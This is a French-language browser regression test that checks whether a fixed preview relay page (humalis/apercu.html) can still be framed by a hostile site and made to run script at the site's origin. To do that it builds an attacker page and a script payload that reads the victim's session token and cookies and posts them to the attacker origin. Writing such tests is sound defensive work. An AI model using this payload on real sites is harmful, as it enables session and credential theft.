// R400-Z7-1 — La page relais d'une « vue document … avec scripts » (humalis/apercu.html) écrivait dans sa propre page
// le document reçu de « la page qui la contient », quelle qu'elle soit. Seul l'en-tête « frame-ancestors » de
// « _headers » empêchait un autre site de l'encadrer : chez un hébergeur qui ne lit pas ce fichier (nginx, Apache, un
// hébergeur de fichiers), n'importe quel site ouvert par un visiteur encadrait le relais, lui envoyait un script, et ce
// script tournait à l'origine du site : stockage local, cookies, session.
//
// Rejouer : NODE_PATH=<node_modules avec playwright> npx vitest run tests/revue-400/z7-1-relais-apercu-autre-site.test.ts
// (Z7_VOIR=<fichier> y écrit ce que l'attaquant a lu, essai par essai.)
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { RAISON_SANS_NAVIGATEUR, SANS_NAVIGATEUR, chromium, construireWeb, ecrireStatique, programme, projetWeb, servirEnHttps, siteAttaquant, siteStatique } from './aide-z7.js';

const SOURCE = programme(
  'page "accueil" :',
  '>variable modele = "<h1 id=t>Bonjour</h1><script>document.getElementById(\'t\').textContent = \'script du document\'</script>"',
  '>titre "Aperçu"',
  '>vue document modele avec description "Aperçu du courriel" et scripts',
);

const SITE = 'https://site.test';
const ATTAQUANT = 'https://attaquant.test';

/** Le script que l'attaquant fait écrire par le relais : il lit ce que seul le site peut lire, et le lui renvoie. */
const VOL = `<script>var lu; try { lu = location.origin + '|' + localStorage.getItem('session') + '|' + document.cookie; } catch (e) { lu = 'refus : ' + e.name; } parent.postMessage('LU ' + lu, '*');<\/script>`;

/** La page de l'attaquant : elle encadre le relais du site (avec ou sans bac à sable) et lui envoie son script. */
const pageAttaquant = (bacASable: string | undefined) => `<!doctype html><title>attaquant</title>
<iframe id="relais" ${bacASable === undefined ? '' : `sandbox="${bacASable}"`} src="${SITE}/humalis/apercu.html"></iframe>
<script>
addEventListener('message', (e) => { if (typeof e.data === 'string' && e.data.startsWith('LU ')) document.title = e.data; });
const cadre = document.getElementById('relais');
cadre.addEventListener('load', () => cadre.contentWindow.postMessage(${JSON.stringify(VOL).replace(/</g, '\\u003c')}, '*'));
</script>`;

describe.skipIf(SANS_NAVIGATEUR)('R400-Z7-1 : un autre site ne fait rien écrire au relais d’aperçu à l’origine du site', { timeout: 300_000 }, () => {
  let navigateur: any;
  const dossiers: Record<string, string> = {};
  beforeAll(async () => {
    dossiers.statique = ecrireStatique('z7-1-statique', siteStatique(SOURCE));
    dossiers.web = construireWeb('z7-1-web', projetWeb(SOURCE));
    navigateur = await chromium();
  }, 600_000);
  afterAll(async () => { await navigateur?.close(); });

  /** La victime a une session sur le site ; elle ouvre ensuite la page de l'attaquant. Rend ce que l'attaquant a lu. */
  async function attaquer(cible: string, entetes: boolean, bacASable: string | undefined): Promise<string> {
    const contexte = await navigateur.newContext();
    await servirEnHttps(contexte, SITE, dossiers[cible], { entetes });
    await siteAttaquant(contexte, ATTAQUANT, { '/': pageAttaquant(bacASable) });
    const page = await contexte.newPage();
    await page.goto(`${SITE}/`);
    await page.evaluate(() => { localStorage.setItem('session', 'jeton-de-la-victime'); document.cookie = 'compte=victime; Secure; SameSite=None'; });
    await page.goto(`${ATTAQUANT}/`);
    await page.waitForTimeout(1200);
    const titre = await page.title();
    if (process.env.Z7_VOIR) (await import('node:fs')).appendFileSync(process.env.Z7_VOIR, [cible, entetes, bacASable, titre].join(' ; ') + '\n');
    await contexte.close();
    return titre;
  }

  for (const cible of ['statique', 'web']) {
    it(`${cible}, hébergeur qui ne lit pas « _headers » : le relais encadré par un autre site n'exécute rien à l'origine du site`, async () => {
      const lu = await attaquer(cible, false, undefined);
      expect(lu, 'le script de l’attaquant a lu le stockage du site').not.toContain('jeton-de-la-victime');
      expect(lu).not.toContain(SITE);
      expect(lu).toBe('attaquant');
    });

    it(`${cible}, hébergeur qui lit « _headers » : un autre site n'encadre pas le relais`, async () => {
      expect(await attaquer(cible, true, undefined)).toBe('attaquant');
    });

    it(`${cible} : encadré dans un bac à sable par l'attaquant, le relais n'a aucune origine et ne lit rien du site`, async () => {
      for (const entetes of [false, true]) {
        const lu = await attaquer(cible, entetes, 'allow-scripts');
        expect(lu).not.toContain('jeton-de-la-victime');
        expect(lu).not.toContain(SITE);
      }
    });

    it(`${cible} : avec « allow-same-origin » en plus, l'attaquant n'obtient toujours rien`, async () => {
      for (const entetes of [false, true]) {
        const lu = await attaquer(cible, entetes, 'allow-scripts allow-same-origin');
        expect(lu).not.toContain('jeton-de-la-victime');
      }
    });

    it(`${cible} : sur le site lui-même, l'aperçu marche toujours et ses scripts tournent, sans accès à la page`, async () => {
      for (const entetes of [false, true]) {
        const contexte = await navigateur.newContext();
        await servirEnHttps(contexte, SITE, dossiers[cible], { entetes });
        const page = await contexte.newPage();
        await page.goto(`${SITE}/`);
        await page.evaluate(() => localStorage.setItem('session', 'jeton-de-la-victime'));
        await page.waitForTimeout(1200);
        const textes: string[] = [];
        const origines: string[] = [];
        for (const cadre of page.frames().filter((c: any) => c !== page.mainFrame())) {
          textes.push(await cadre.evaluate(() => document.body?.innerText ?? ''));
          origines.push(await cadre.evaluate(() => self.origin));
        }
        expect(textes.join('|'), `entetes=${entetes}`).toContain('script du document');
        // Aucun cadre de l'aperçu n'a l'origine du site.
        expect(origines.every((o) => o === 'null'), origines.join(',')).toBe(true);
        await contexte.close();
      }
    });
  }

  it('ouvert seul dans un onglet, le relais n’écrit rien', async () => {
    const contexte = await navigateur.newContext();
    await servirEnHttps(contexte, SITE, dossiers.statique, { entetes: false });
    const page = await contexte.newPage();
    await page.goto(`${SITE}/humalis/apercu.html`);
    await page.evaluate((vol: string) => window.postMessage(vol, '*'), `<p id="ecrit">écrit</p>`);
    await page.waitForTimeout(300);
    expect(await page.locator('#ecrit').count()).toBe(0);
    await contexte.close();
  });
});

describe.runIf(SANS_NAVIGATEUR)('R400-Z7-1 (sans navigateur)', () => {
  it.skip(RAISON_SANS_NAVIGATEUR, () => {});
});
